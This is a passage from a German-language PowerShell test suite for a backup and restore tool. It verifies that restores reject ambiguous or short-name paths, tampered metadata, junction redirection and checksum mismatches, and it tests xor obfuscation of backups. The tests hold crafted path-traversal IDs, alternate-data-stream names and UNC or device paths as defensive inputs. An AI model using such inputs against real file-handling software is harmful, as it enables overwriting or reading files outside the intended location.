        Assert-WaechterGleich 0 @([System.IO.Directory]::GetFiles((Split-Path $datei), '*.tmp')).Count 'keine Temp-Datei uebrig'
        [System.IO.File]::Delete($datei)
        $r = Restore-WaechterSicherung -Id $s.Id
        Assert-WaechterWahr $r.Erfolg ('Restore an den Originalort: ' + $r.Text)
        Assert-WaechterGleich 'Original' ([System.IO.File]::ReadAllText($datei)) 'Inhalt wiederhergestellt'
        [System.IO.File]::Delete($datei)
        [System.IO.Directory]::Delete((Split-Path $datei))
        $r = Restore-WaechterSicherung -Id $s.Id
        Assert-WaechterWahr ($r.Erfolg -and [System.IO.File]::Exists($datei)) ('Originalort samt fehlendem Ordner: ' + $r.Text)
        $r = Restore-WaechterSicherung -Id $s.Id -Ziel ('  ' + $datei)
        Assert-WaechterWahr ((-not $r.Erfolg) -and $r.Text.Contains('existiert bereits')) ('-Ziel gleich dem Originalort (Leerraum davor) zaehlt als dieselbe Datei: ' + $r.Text)
        $anders = Join-Path $ordner 'neu\b.txt'
        $r = Restore-WaechterSicherung -Id $s.Id -Ziel $anders
        Assert-WaechterFalsch $r.Erfolg ('-Ziel in fehlendem Ordner abgelehnt: ' + $r.Text)
        Assert-WaechterWahr ($r.Text.Contains('Zielordner fehlt')) ('Erklaerung: ' + $r.Text)
        Assert-WaechterFalsch ([System.IO.Directory]::Exists((Split-Path $anders))) '-Ziel: kein Ordner angelegt'
        [void][System.IO.Directory]::CreateDirectory((Split-Path $anders))
        $r = Restore-WaechterSicherung -Id $s.Id -Ziel $anders
        Assert-WaechterWahr ($r.Erfolg -and [System.IO.File]::Exists($anders)) ('-Ziel: ' + $r.Text)
        [System.IO.File]::WriteAllText($anders, 'Bereinigt')
        $r = Restore-WaechterSicherung -Id $s.Id -Ziel $anders -ErwarteterZielHash (Get-WaechterDateiHash -Pfad $anders)
        Assert-WaechterWahr $r.Erfolg ('-Ziel mit ErwarteterZielHash: ' + $r.Text)
        Assert-WaechterGleich 'Original' ([System.IO.File]::ReadAllText($anders)) '-Ziel ersetzt'
        Assert-WaechterGleich 0 @([System.IO.Directory]::GetFiles((Split-Path $anders), '*.tmp')).Count 'keine Temp-Datei uebrig (-Ziel)'
        Assert-WaechterWahr ([System.IO.File]::Exists((Get-WaechterPfad -Art Protokoll))) 'protokoll.log geschrieben'
        Assert-WaechterWahr ((Get-WaechterPfad -Art Sicherungen).StartsWith($ordner)) 'Sicherung im Datenordner'
    } finally { Set-WaechterDatenOrdner -Pfad (Get-WaechterPfad -Art Basis); Remove-WaechterTestOrdner $ordner }
}

function Remove-KernTestBaumExakt {
    param([Parameter(Mandatory = $true)][string]$Ordner)
    $x = '\\?\' + $Ordner
    if (-not [System.IO.Directory]::Exists($x)) { return }
    $stapel = [System.Collections.Generic.Stack[string]]::new()
    $reihe = [System.Collections.Generic.List[string]]::new()
    $stapel.Push($x)
    while ($stapel.Count -gt 0) {
        $d = $stapel.Pop()
        $reihe.Add($d)
        if (([int][System.IO.File]::GetAttributes($d) -band [int][System.IO.FileAttributes]::ReparsePoint) -ne 0) { continue }
        foreach ($datei in [System.IO.Directory]::GetFiles($d)) { [System.IO.File]::SetAttributes($datei, [System.IO.FileAttributes]::Normal); [System.IO.File]::Delete($datei) }
        foreach ($u in [System.IO.Directory]::GetDirectories($d)) { $stapel.Push($u) }
    }
    for ($i = $reihe.Count - 1; $i -ge 1; $i--) { [System.IO.Directory]::Delete($reihe[$i], $false) }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Wiederherstellung: mehrdeutiger Bestandteil im Weg legt nie einen Nachbarordner an, auch nicht in Kurznamenform' -Skript {
    $ordner = New-WaechterTestOrdner 'rueck'
    $o = [System.StringComparison]::Ordinal
    $nb = [string][char]0xA0
    $nel = [string][char]0x85
    $x = '\\?\' + $ordner
    $datenOrdner = $ordner + '\sicherungsdaten'
    $bild = {
        $liste = [System.Collections.Generic.List[string]]::new()
        foreach ($e in [System.IO.Directory]::GetFileSystemEntries($x, '*', [System.IO.SearchOption]::AllDirectories)) {
            if ([string]::Equals($e, ($x + '\sicherungsdaten'), [System.StringComparison]::OrdinalIgnoreCase) -or $e.StartsWith(($x + '\sicherungsdaten\'), [System.StringComparison]::OrdinalIgnoreCase)) { continue }
            $laenge = ''
            if ([System.IO.File]::Exists($e)) { $laenge = ':' + ([System.IO.FileInfo]::new($e)).Length }
            $liste.Add($e + $laenge)
        }
        $liste.Sort([System.StringComparer]::Ordinal)
        return ($liste.ToArray() -join '|')
    }
    try {
        Set-WaechterDatenOrdner -Pfad $datenOrdner
        $quelle = $ordner + '\projekt\a.txt'
        [void][System.IO.Directory]::CreateDirectory($ordner + '\projekt')
        [System.IO.File]::WriteAllText($quelle, 'Write-Output test original')
        $s = Save-WaechterSicherung -Pfad $quelle -Grund 'Test'

        $faelle = @(
            @{ Teil = 'daten3 '; Zeichen = 'U+0020 (Leerzeichen)'; Nachbar = 'daten3' }
            @{ Teil = 'daten4..'; Zeichen = 'U+002E (Punkt)'; Nachbar = 'daten4' }
            @{ Teil = ('daten5' + $nb); Zeichen = 'U+00A0 (geschuetztes Leerzeichen)'; Nachbar = 'daten5' }
            @{ Teil = ('daten6' + $nel); Zeichen = 'U+0085 (Zeilenende NEL)'; Nachbar = 'daten6' }
            @{ Teil = 'daten7.'; Zeichen = 'U+002E (Punkt)'; Nachbar = 'daten7' }
            @{ Teil = 'wieder1 '; Zeichen = 'U+0020 (Leerzeichen)'; Nachbar = 'wieder1' }
            @{ Teil = 'wieder2..'; Zeichen = 'U+002E (Punkt)'; Nachbar = 'wieder2' }
            @{ Teil = ('wieder3' + $nb); Zeichen = 'U+00A0 (geschuetztes Leerzeichen)'; Nachbar = 'wieder3' }
        )
        foreach ($f in $faelle) {
            $p = $ordner + '\' + $f.Teil + '\x'
            $name = 'mitten [' + (ConvertTo-WaechterAnzeigeText $f.Teil) + ']'
            Assert-WaechterGleichExakt ('ein Ordner auf dem Weg endet auf ' + $f.Zeichen) (Split-WaechterLokalPfad $p -MitGrund).Mehrdeutig ($name + ': Split')
            Assert-WaechterGleichExakt 'Mehrdeutig' (Get-WaechterNetzwerkPruefung -Pfad $p).Art ($name + ': Netzwerkpruefung')
            Assert-WaechterGleich $null (ConvertTo-WaechterSicheresZiel ($p + '\a.txt')) ($name + ': kein sicheres Ziel')
            $vorher = & $bild
            $r = Restore-WaechterSicherung -Id $s.Id -Ziel ($ordner + '\' + $f.Teil + '\a.txt')
            Assert-WaechterFalsch $r.Erfolg ($name + ': abgelehnt')
            Assert-WaechterWahr ($r.Text.Contains('nicht eindeutig')) ($name + ': Erklaerung ' + $r.Text)
            Assert-WaechterGleichExakt $vorher (& $bild) ($name + ': Testordner unveraendert')
            Assert-WaechterFalsch ([System.IO.Directory]::Exists($x + '\' + $f.Nachbar)) ($name + ': kein Nachbarordner')
            Assert-WaechterFalsch ([System.IO.Directory]::Exists($x + '\' + $f.Teil)) ($name + ': auch der mehrdeutige Ordner nicht')
        }

        $mOrdner = $x + '\wieder1 '
        [void][System.IO.Directory]::CreateDirectory($mOrdner)
        [System.IO.File]::WriteAllText($mOrdner + '\a.txt', 'Write-Output test mehrdeutig')
        $s2 = Save-WaechterSicherung -Pfad ($ordner + '\wieder1 \a.txt') -Grund 'Test'
        Assert-WaechterGleichExakt ($x + '\wieder1 \a.txt') $s2.OriginalPfad 'Sicherung: OriginalPfad in exakter Form'
        Assert-WaechterGleichExakt (Get-WaechterHash 'Write-Output test mehrdeutig') $s2.Sha256 'Sicherung: Inhalt der mehrdeutigen Datei'
        $s3 = Save-WaechterSicherung -Pfad ($x + '\wieder1 \a.txt') -Grund 'Test'
        Assert-WaechterGleichExakt $s2.OriginalPfad $s3.OriginalPfad 'Sicherung: Rohtext und exakte Form ergeben denselben OriginalPfad'
        Remove-KernTestBaumExakt -Ordner ($ordner + '\wieder1 ')
        [System.IO.Directory]::Delete($mOrdner)
        $vorher = & $bild
        $r = Restore-WaechterSicherung -Id $s2.Id
        Assert-WaechterWahr $r.Erfolg ('aus der Sicherung: ' + $r.Text)
        Assert-WaechterGleichExakt ($x + '\wieder1 \a.txt') $r.Ziel 'Ziel in exakter Form'
        Assert-WaechterGleichExakt 'Write-Output test mehrdeutig' ([System.IO.File]::ReadAllText($x + '\wieder1 \a.txt')) 'genau dort wiederhergestellt'
        Assert-WaechterFalsch ([System.IO.Directory]::Exists($x + '\wieder1')) 'kein Nachbarordner wieder1'
        $nachher = & $bild
        Assert-WaechterGleich ($vorher.Split('|').Count + 2) ($nachher.Split('|').Count) 'genau Ordner und Datei neu'
        $r = Restore-WaechterSicherung -Id $s2.Id -Ziel ($ordner + '\wieder1 \b.txt')
        Assert-WaechterWahr ((-not $r.Erfolg) -and $r.Text.Contains('nicht eindeutig')) ('anderes mehrdeutiges Ziel: ' + $r.Text)
        $r = Restore-WaechterSicherung -Id $s2.Id -Ziel ($ordner + '\wieder1 \a.txt')
        Assert-WaechterWahr ((-not $r.Erfolg) -and $r.Text.Contains('existiert bereits')) ('Originalort als Rohtext: ' + $r.Text)
        Remove-KernTestBaumExakt -Ordner ($ordner + '\wieder1 ')
        [System.IO.Directory]::Delete($mOrdner)
        $r = Restore-WaechterSicherung -Id $s2.Id -Ziel ($ordner + '\wieder1 \a.txt')
        Assert-WaechterWahr ($r.Erfolg -and [System.IO.File]::Exists($x + '\wieder1 \a.txt')) ('Originalort als Rohtext, Ordner fehlt: ' + $r.Text)
        Assert-WaechterFalsch ([System.IO.Directory]::Exists($x + '\wieder1')) 'auch dabei kein Nachbarordner'

        $nachbar = $ordner + '\projekt\b.txt'
        [System.IO.File]::WriteAllText($nachbar, 'Write-Output test nachbar')
        [System.IO.File]::WriteAllText($x + '\projekt\b.txt.', 'Write-Output test punkt')
        $s4 = Save-WaechterSicherung -Pfad ($ordner + '\projekt\b.txt.') -Grund 'Test'
        Assert-WaechterGleichExakt ($x + '\projekt\b.txt.') $s4.OriginalPfad 'b.txt.: OriginalPfad exakt'
        Assert-WaechterGleichExakt (Get-WaechterHash 'Write-Output test punkt') $s4.Sha256 'b.txt.: nicht der Nachbar gesichert'
        Assert-WaechterGleichExakt 'inhalt.sicherung' ([System.IO.Path]::GetFileName($s4.KopiePfad)) 'b.txt.: verschleierte Kopie unter festem Namen'
        $s5 = Save-WaechterSicherung -Pfad ($ordner + '\projekt\b.txt.') -Grund 'Test' -Klartext
        Assert-WaechterGleichExakt 'b.txt.sicherung' ([System.IO.Path]::GetFileName($s5.KopiePfad)) 'b.txt. -Klartext: eindeutiger Name der Kopie'
        Assert-WaechterGleichExakt 'Write-Output test punkt' ([System.IO.File]::ReadAllText($s5.KopiePfad)) 'b.txt. -Klartext: Kopie unveraendert'
        [System.IO.File]::WriteAllText($x + '\projekt\b.txt.', 'Write-Output test bereinigt')
        $r = Restore-WaechterSicherung -Id $s4.Id -ErwarteterZielHash (Get-WaechterHash 'Write-Output test bereinigt')
        Assert-WaechterWahr $r.Erfolg ('b.txt.: ersetzt mit -ErwarteterZielHash: ' + $r.Text)
        Assert-WaechterGleichExakt 'Write-Output test punkt' ([System.IO.File]::ReadAllText($x + '\projekt\b.txt.')) 'b.txt.: Inhalt zurueck'
        [System.IO.File]::Delete($x + '\projekt\b.txt.')
        $r = Restore-WaechterSicherung -Id $s4.Id
        Assert-WaechterWahr ($r.Erfolg -and [System.IO.File]::Exists($x + '\projekt\b.txt.')) ('b.txt.: wiederhergestellt: ' + $r.Text)
        Assert-WaechterGleichExakt 'Write-Output test nachbar' ([System.IO.File]::ReadAllText($nachbar)) 'Nachbar b.txt unveraendert'
        Assert-WaechterGleich 0 @([System.IO.Directory]::GetFiles($x + '\projekt', '*.tmp')).Count 'keine Temp-Datei uebrig'

        $kOrdner = $x + '\LANGER~1'
        [void][System.IO.Directory]::CreateDirectory($kOrdner)
        [System.IO.File]::WriteAllText($kOrdner + '\c.txt.', 'Write-Output test kurzname')
        Assert-WaechterGleich $null (Get-WaechterSchreibZiel -Pfad ($ordner + '\LANGER~1\c.txt.')) 'Kurznamenform: mehrdeutiges Schreibziel abgelehnt'
        Assert-WaechterGleich $null (Get-WaechterSchreibZiel -Pfad ($ordner + '\LANGER~1\d.txt')) 'Kurznamenform: eindeutiges Schreibziel abgelehnt'
        Assert-WaechterWahr ($null -ne (Get-WaechterSchreibZiel -Pfad ($ordner + '\LANGER1\c.txt.'))) 'Gegenprobe: mehrdeutig ohne Kurznamenform angenommen'
        Assert-WaechterWahr ($null -ne (Get-WaechterSchreibZiel -Pfad ($ordner + '\a~b\c.txt.'))) 'Gegenprobe: a~b hat keine Kurznamenform'
        $fehler = $null
        try { [void](Save-WaechterSicherung -Pfad ($ordner + '\LANGER~1\c.txt.') -Grund 'Test') } catch { $fehler = $_.Exception.Message }
        Assert-WaechterWahr ($null -ne $fehler) 'Kurznamenform: mehrdeutige Quelle wird nicht gesichert'
        [System.IO.File]::Delete($kOrdner + '\c.txt.')
        [System.IO.File]::WriteAllText($x + '\projekt\c.txt.', 'Write-Output test kurzname')
        $s6 = Save-WaechterSicherung -Pfad ($ordner + '\projekt\c.txt.') -Grund 'Test'
        [System.IO.File]::Delete($x + '\projekt\c.txt.')
        $metaText = [System.IO.File]::ReadAllText($s6.MetaPfad)
        $metaNeu = $metaText.Replace('\\projekt\\c.txt.', '\\LANGER~1\\c.txt.')
        Assert-WaechterWahr (-not [string]::Equals($metaText, $metaNeu, $o)) 'meta.json: OriginalPfad umgeschrieben'
        [System.IO.File]::WriteAllText($s6.MetaPfad, $metaNeu, (New-Object System.Text.UTF8Encoding($false)))
        Assert-WaechterGleichExakt ($x + '\LANGER~1\c.txt.') ([string](Get-WaechterSicherung -Id $s6.Id).OriginalPfad) 'meta.json: neuer OriginalPfad gelesen'
        $vorher = & $bild
        $r = Restore-WaechterSicherung -Id $s6.Id
        Assert-WaechterFalsch $r.Erfolg ('Kurznamenform als OriginalPfad abgelehnt: ' + $r.Text)
        $r = Restore-WaechterSicherung -Id $s6.Id -Ziel ($ordner + '\LANGER~1\c.txt.')
        Assert-WaechterFalsch $r.Erfolg ('Kurznamenform als -Ziel abgelehnt: ' + $r.Text)
        Assert-WaechterGleichExakt $vorher (& $bild) 'Kurznamenform: Testordner unveraendert'
        Assert-WaechterFalsch ([System.IO.File]::Exists($kOrdner + '\c.txt.')) 'Kurznamenform: nichts geschrieben'
    } finally {
        Set-WaechterDatenOrdner -Pfad (Get-WaechterPfad -Art Basis)
        Remove-KernTestBaumExakt -Ordner $ordner
        Remove-WaechterTestOrdner $ordner
    }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Sicherung: Traversal-Ids, fremde meta.json, Manipulation, Umleitung' -Skript {
    $ordner = New-WaechterTestOrdner 'restore'
    try {
        Set-WaechterDatenOrdner -Pfad (Join-Path $ordner 'daten')
        $ziel = Join-Path $ordner 'ziel\ueberschrieben.txt'
        [void][System.IO.Directory]::CreateDirectory((Split-Path $ziel))
        $fremd = Join-Path $ordner 'fremd\s-qa'
        [void][System.IO.Directory]::CreateDirectory($fremd)
        $probe = Join-Path $fremd 'probe.txt'
        [System.IO.File]::WriteAllText($probe, 'Write-Output test')
        Export-WaechterJson -Objekt ([ordered]@{ Id = 's-qa'; OriginalPfad = $ziel; Dateiname = 'probe.txt'; Sha256 = (Get-WaechterDateiHash -Pfad $probe) }) -Pfad (Join-Path $fremd 'meta.json')
        [void](Get-WaechterPfad -Art Sicherungen -Erstellen)
        foreach ($id in @('..\..\..\fremd\s-qa', '..\..\fremd\s-qa', 's-qa', 'S-20261206-120000-abcd', 's-20261206-120000-ABCD', 's-20261206-120000-abcd\..\x',
                          'C:\x', ' s-20261206-120000-abcd', 's-20261206-120000-abcd ', '')) {
            Assert-WaechterFalsch (Test-WaechterSicherungId $id) ('Test-WaechterSicherungId: "' + $id + '"')
            $r = Restore-WaechterSicherung -Id $id
            Assert-WaechterFalsch $r.Erfolg ('ungueltige Id akzeptiert: "' + $id + '"')
        }
        Assert-WaechterGleich $null (Get-WaechterSicherung -Id '..\..\..\fremd\s-qa') 'Get-WaechterSicherung mit Traversal'
        Assert-WaechterFalsch ([System.IO.File]::Exists($ziel)) 'nichts geschrieben (Traversal)'

        $quelle = Join-Path $ordner 'projekt\a.txt'
        [void][System.IO.Directory]::CreateDirectory((Split-Path $quelle))
        [System.IO.File]::WriteAllText($quelle, 'Original')
        $s = Save-WaechterSicherung -Pfad $quelle -Grund 'Test'
        [System.IO.File]::Delete($quelle)
        $echteMeta = [ordered]@{}
        foreach ($feld in (Get-WaechterSicherung -Id $s.Id).PSObject.Properties) { $echteMeta[$feld.Name] = $feld.Value }
        Assert-WaechterGleich $s.Sha256 $echteMeta['Sha256'] 'Vorlage: echte meta.json'
        $schreibeMeta = {
            param([hashtable]$Aenderung)
            $m = [ordered]@{}
            foreach ($schl in $echteMeta.Keys) { $m[$schl] = $echteMeta[$schl] }
            foreach ($schl in $Aenderung.Keys) { $m[$schl] = $Aenderung[$schl] }
            Export-WaechterJson -Objekt $m -Pfad $s.MetaPfad
        }
        $faelle = @(
            @{ Fall = 'meta.json einer anderen Id'; Aenderung = @{ Id = 's-20000101-000000-abcd' } }
            @{ Fall = 'Dateiname mit Pfadteilen'; Aenderung = @{ Dateiname = '..\..\..\ziel\x.txt' } }
            @{ Fall = 'Dateiname meta.json'; Aenderung = @{ Dateiname = 'meta.json' } }
            @{ Fall = 'Dateiname mit Datenstrom'; Aenderung = @{ Dateiname = 'a.txt:strom' } }
            @{ Fall = 'falsche Pruefsumme'; Aenderung = @{ Sha256 = ('0' * 64) } }
            @{ Fall = 'Pruefsumme fehlt'; Aenderung = @{ Sha256 = 'kaputt' } }
            @{ Fall = 'Netzwerkziel'; Aenderung = @{ OriginalPfad = '\\server\freigabe\a.txt' } }
            @{ Fall = 'Ziel mit Datenstrom'; Aenderung = @{ OriginalPfad = ($quelle + ':strom') } }
            @{ Fall = 'Geraetepfad'; Aenderung = @{ OriginalPfad = ('\\?\' + $quelle) } }
        )
        foreach ($fall in $faelle) {
            & $schreibeMeta $fall.Aenderung
            $r = Restore-WaechterSicherung -Id $s.Id
            Assert-WaechterFalsch $r.Erfolg ('abgelehnt erwartet: ' + $fall.Fall)
            Assert-WaechterFalsch ([System.IO.File]::Exists($quelle)) ('nichts geschrieben: ' + $fall.Fall)
        }
        & $schreibeMeta @{}
        $echteKopie = [System.IO.File]::ReadAllBytes($s.KopiePfad)
        [System.IO.File]::WriteAllText($s.KopiePfad, 'Manipuliert')
        $r = Restore-WaechterSicherung -Id $s.Id
        Assert-WaechterFalsch $r.Erfolg 'veraenderte Sicherungsdatei'
        Assert-WaechterWahr ($r.Text -match 'Pruefsumme') ('Erklaerung: ' + $r.Text)
        [System.IO.File]::WriteAllBytes($s.KopiePfad, $echteKopie)

        $echt = Join-Path $ordner 'ziel-echt'
        [void][System.IO.Directory]::CreateDirectory($echt)
        $link = Join-Path $ordner 'ziel-link'
        $null = & cmd.exe /d /c ('mklink /J "' + $link + '" "' + $echt + '"')
        Assert-WaechterWahr ([System.IO.Directory]::Exists($link)) 'Junction angelegt'
        $r = Restore-WaechterSicherung -Id $s.Id -Ziel (Join-Path $link 'a.txt')
        Assert-WaechterFalsch $r.Erfolg 'Ziel ueber Junction'
        Assert-WaechterFalsch ([System.IO.File]::Exists((Join-Path $echt 'a.txt'))) 'nichts hinter der Junction geschrieben'
        $umgeleitet = Join-Path (Get-WaechterPfad -Art Sicherungen) 's-20000101-000000-beef'
        $fremd2 = Join-Path $ordner 'fremd2'
        [void][System.IO.Directory]::CreateDirectory($fremd2)
        [System.IO.File]::WriteAllText((Join-Path $fremd2 'probe.txt'), 'Write-Output test')
        Export-WaechterJson -Objekt ([ordered]@{ Id = 's-20000101-000000-beef'; OriginalPfad = $ziel; Dateiname = 'probe.txt'; Sha256 = (Get-WaechterDateiHash -Pfad (Join-Path $fremd2 'probe.txt')) }) -Pfad (Join-Path $fremd2 'meta.json')
        $null = & cmd.exe /d /c ('mklink /J "' + $umgeleitet + '" "' + $fremd2 + '"')
        Assert-WaechterWahr ([System.IO.Directory]::Exists($umgeleitet)) 'Junction als Sicherungsordner angelegt'
        $r = Restore-WaechterSicherung -Id 's-20000101-000000-beef'
        Assert-WaechterFalsch $r.Erfolg 'umgeleiteter Sicherungsordner'
        Assert-WaechterFalsch ([System.IO.File]::Exists($ziel)) 'nichts geschrieben (umgeleiteter Sicherungsordner)'

        $r = Restore-WaechterSicherung -Id $s.Id
        Assert-WaechterWahr $r.Erfolg ('Gegenprobe: ' + $r.Text)
        Assert-WaechterGleich 'Original' ([System.IO.File]::ReadAllText($quelle)) 'Gegenprobe Inhalt'
    } finally { Set-WaechterDatenOrdner -Pfad (Get-WaechterPfad -Art Basis); Remove-WaechterTestOrdner $ordner }
}

Register-WaechterTest -Gruppe 'Common' -Name 'Sicherung verschleiert (xor16): kein Klartext (UTF-8/UTF-16LE), 64-KB-Bloecke, byte-genau zurueck, Manipulation abgelehnt, alte Klartext-Sicherungen lesbar' -Skript {
    $ordner = New-WaechterTestOrdner 'xor'
    try {
        Set-WaechterDatenOrdner -Pfad (Join-Path $ordner 'daten')
        $latin = [System.Text.Encoding]::GetEncoding(28591)
        $nullen = Join-Path $ordner 'nullen.bin'
        [System.IO.File]::WriteAllBytes($nullen, (New-Object byte[] 20))
        $nullenX = Join-Path $ordner 'nullen.xor'
        $v = Save-WaechterVerschleiert -Quelle $nullen -Ziel $nullenX
        $strom = '5A-C3-91-2E-7B-E4-08-B6-3D-F1-66-9A-14-CF-53-A8-5A-C3-91-2E'
        Assert-WaechterGleichExakt $strom ([System.BitConverter]::ToString([System.IO.File]::ReadAllBytes($nullenX))) 'Schluesselstrom'
        Assert-WaechterGleich 20 $v.Laenge 'Laenge'
        Assert-WaechterGleichExakt (Get-WaechterDateiHash -Pfad $nullen) $v.Sha256 'Sha256 des Klartexts'
        Assert-WaechterGleichExakt 'xor16' $v.Verfahren 'Verfahren'
        Assert-WaechterFehler { Save-WaechterVerschleiert -Quelle $nullen -Ziel $nullenX } 'vorhandenes Ziel wird nie ueberschrieben'
        Assert-WaechterGleichExakt $strom ([System.BitConverter]::ToString([System.IO.File]::ReadAllBytes($nullenX))) 'vorhandenes Ziel unveraendert'
        foreach ($laenge in @(0, 65536, 65537)) {
            $q = Join-Path $ordner ('grenze-' + $laenge + '.bin')
            $daten = New-Object byte[] $laenge
            (New-Object System.Random $laenge).NextBytes($daten)
            [System.IO.File]::WriteAllBytes($q, $daten)
            $vx = Save-WaechterVerschleiert -Quelle $q -Ziel ($q + '.xor')
            Assert-WaechterGleich ([long]$laenge) ([long]$vx.Laenge) ('Laenge ' + $laenge)
            Assert-WaechterWahr (Test-WaechterVerschleiertInhalt -Pfad ($q + '.xor') -Sha256 $vx.Sha256 -Laenge $laenge) ('Pruefung ' + $laenge)
            Restore-WaechterVerschleiert -Quelle ($q + '.xor') -Ziel ($q + '.zurueck') -Sha256 $vx.Sha256 -Laenge $laenge
            Assert-WaechterGleichExakt (Get-WaechterDateiHash -Pfad $q) (Get-WaechterDateiHash -Pfad ($q + '.zurueck')) ('byte-genau zurueck: ' + $laenge)
        }
        Assert-WaechterFalsch (Test-WaechterVerschleiertInhalt -Pfad $nullenX -Sha256 $v.Sha256 -Laenge 19) 'falsche Laenge'
        Assert-WaechterFalsch (Test-WaechterVerschleiertInhalt -Pfad $nullenX -Sha256 ('0' * 64) -Laenge 20) 'falsche Pruefsumme'
        Assert-WaechterFalsch (Test-WaechterVerschleiertInhalt -Pfad $nullenX -Sha256 'kein-hash' -Laenge 20) 'ungueltige Pruefsumme'
        Assert-WaechterFalsch (Test-WaechterVerschleiertInhalt -Pfad (Join-Path $ordner 'fehlt.xor') -Sha256 $v.Sha256 -Laenge 20) 'fehlende Datei'
        Assert-WaechterFehler { Restore-WaechterVerschleiert -Quelle $nullenX -Ziel (Join-Path $ordner 'nie.bin') -Sha256 ('0' * 64) -Laenge 20 } 'Pruefsumme passt nicht'
        Assert-WaechterFalsch ([System.IO.File]::Exists((Join-Path $ordner 'nie.bin'))) 'vor dem Schreiben geprueft: kein Ziel angelegt'

        $marke = 'Write-Output test Sicherung verschleiert'
        $utf8 = [System.Text.Encoding]::UTF8.GetBytes($marke)
        $utf16 = [System.Text.Encoding]::Unicode.GetBytes($marke)
        $gesamt = 2 * 65536 + 3
        $inhalt = New-Object byte[] $gesamt
        (New-Object System.Random 61).NextBytes($inhalt)
        foreach ($pos in @(0, 65520, 100000, 131030)) { [System.Array]::Copy($utf8, 0, $inhalt, $pos, $utf8.Length) }
        foreach ($pos in @(1000, 130900)) { [System.Array]::Copy($utf16, 0, $inhalt, $pos, $utf16.Length) }
        for ($i = 0; $i -lt 256; $i++) { $inhalt[5000 + $i] = [byte]$i }
        $quelle = Join-Path $ordner 'projekt\probe.bin'
        [void][System.IO.Directory]::CreateDirectory((Split-Path $quelle))
        [System.IO.File]::WriteAllBytes($quelle, $inhalt)
        $hash = Get-WaechterDateiHash -Pfad $quelle
        $s = Save-WaechterSicherung -Pfad $quelle -Grund 'Test' -FundId 'PROJ-0000000000000000'
        Assert-WaechterWahr ([bool]$s.Verschleiert) 'Standard: verschleiert'
        Assert-WaechterGleichExakt $hash $s.Sha256 'Sha256 des Klartexts'
        Assert-WaechterGleich ([long]$gesamt) ([long]$s.Groesse) 'Groesse'
        Assert-WaechterGleichExakt 'inhalt.sicherung' ([System.IO.Path]::GetFileName($s.KopiePfad)) 'fester Name der Kopie'
        $meta = Get-WaechterSicherung -Id $s.Id
        Assert-WaechterWahr (($meta.Verschleiert -is [bool]) -and $meta.Verschleiert) 'meta: Verschleiert'
        Assert-WaechterGleichExakt 'xor16' ([string]$meta.Verfahren) 'meta: Verfahren'
        Assert-WaechterGleich ([long]$gesamt) ([long]$meta.Groesse) 'meta: Groesse'
        Assert-WaechterGleichExakt $hash ([string]$meta.Sha256) 'meta: Sha256 des Klartexts'
        $ablage = [System.IO.File]::ReadAllBytes($s.KopiePfad)
        Assert-WaechterGleich $gesamt $ablage.Length 'Laenge der Ablage'
        $ablageText = $latin.GetString($ablage)
        foreach ($teil in @($utf8, $utf16, [System.Text.Encoding]::UTF8.GetBytes('Write-Output'), [System.Text.Encoding]::Unicode.GetBytes('Write-Output'))) {
            Assert-WaechterFalsch ($ablageText.IndexOf($latin.GetString($teil), [System.StringComparison]::Ordinal) -ge 0) ('kein Klartext in der Ablage (' + $teil.Length + ' Bytes)')
        }
        Assert-WaechterFalsch ($latin.GetString($inhalt).IndexOf($latin.GetString($ablage, 0, 64), [System.StringComparison]::Ordinal) -ge 0) 'Ablage ist nicht der Inhalt'

        [System.IO.File]::Delete($quelle)
        $r = Restore-WaechterSicherung -Id $s.Id
        Assert-WaechterWahr $r.Erfolg ('an den Originalort: ' + $r.Text)
        Assert-WaechterGleichExakt $hash (Get-WaechterDateiHash -Pfad $quelle) 'byte-genau zurueck'
        [System.IO.File]::WriteAllText($quelle, 'Write-Output test bereinigt')
        $r = Restore-WaechterSicherung -Id $s.Id -ErwarteterZielHash (Get-WaechterDateiHash -Pfad $quelle)
        Assert-WaechterWahr $r.Erfolg ('ersetzt: ' + $r.Text)
        Assert-WaechterGleichExakt $hash (Get-WaechterDateiHash -Pfad $quelle) 'ersetzt: byte-genau'
        Assert-WaechterGleich 0 @([System.IO.Directory]::GetFiles((Split-Path $quelle), '*.tmp')).Count 'keine Temp-Datei uebrig'

        [System.IO.File]::Delete($quelle)
        $kaputt = [byte[]]$ablage.Clone(); $kaputt[70000] = $kaputt[70000] -bxor 1
        $kurz = New-Object byte[] ($gesamt - 1); [System.Array]::Copy($ablage, $kurz, $gesamt - 1)
        $lang = New-Object byte[] ($gesamt + 1); [System.Array]::Copy($ablage, $lang, $gesamt)
        foreach ($fall in @(@{ Name = 'ein Byte'; Daten = $kaputt }, @{ Name = 'gekuerzt'; Daten = $kurz }, @{ Name = 'verlaengert'; Daten = $lang })) {
            [System.IO.File]::WriteAllBytes($s.KopiePfad, $fall.Daten)
            $r = Restore-WaechterSicherung -Id $s.Id
            Assert-WaechterFalsch $r.Erfolg ('manipuliert (' + $fall.Name + ')')
            Assert-WaechterWahr ($r.Text -match 'Pruefsumme') ('Erklaerung (' + $fall.Name + '): ' + $r.Text)
            Assert-WaechterFalsch ([System.IO.File]::Exists($quelle)) ('nichts geschrieben (' + $fall.Name + ')')
        }
        [System.IO.File]::WriteAllBytes($s.KopiePfad, $ablage)
        $vorlage = [ordered]@{}
        foreach ($feld in $meta.PSObject.Properties) { $vorlage[$feld.Name] = $feld.Value }
        foreach ($fall in @(@{ Verfahren = 'xor99' }, @{ Verschleiert = 'true' }, @{ Groesse = $null }, @{ Groesse = -1 }, @{ Groesse = ($gesamt - 1) }, @{ Verschleiert = $false })) {
            $m = [ordered]@{}
            foreach ($k in $vorlage.Keys) { $m[$k] = $vorlage[$k] }
            foreach ($k in $fall.Keys) { $m[$k] = $fall[$k] }
            Export-WaechterJson -Objekt $m -Pfad $s.MetaPfad
            $r = Restore-WaechterSicherung -Id $s.Id
            Assert-WaechterFalsch $r.Erfolg ('meta.json abgelehnt: ' + (@($fall.Keys) -join ',') + '=' + (@($fall.Values) -join ','))
            Assert-WaechterFalsch ([System.IO.File]::Exists($quelle)) 'nichts geschrieben (meta.json)'
        }
        Export-WaechterJson -Objekt $vorlage -Pfad $s.MetaPfad
        $r = Restore-WaechterSicherung -Id $s.Id
        Assert-WaechterWahr $r.Erfolg ('Gegenprobe: ' + $r.Text)
        Assert-WaechterGleichExakt $hash (Get-WaechterDateiHash -Pfad $quelle) 'Gegenprobe byte-genau'

        $k = Save-WaechterSicherung -Pfad $quelle -Grund 'Test' -Klartext
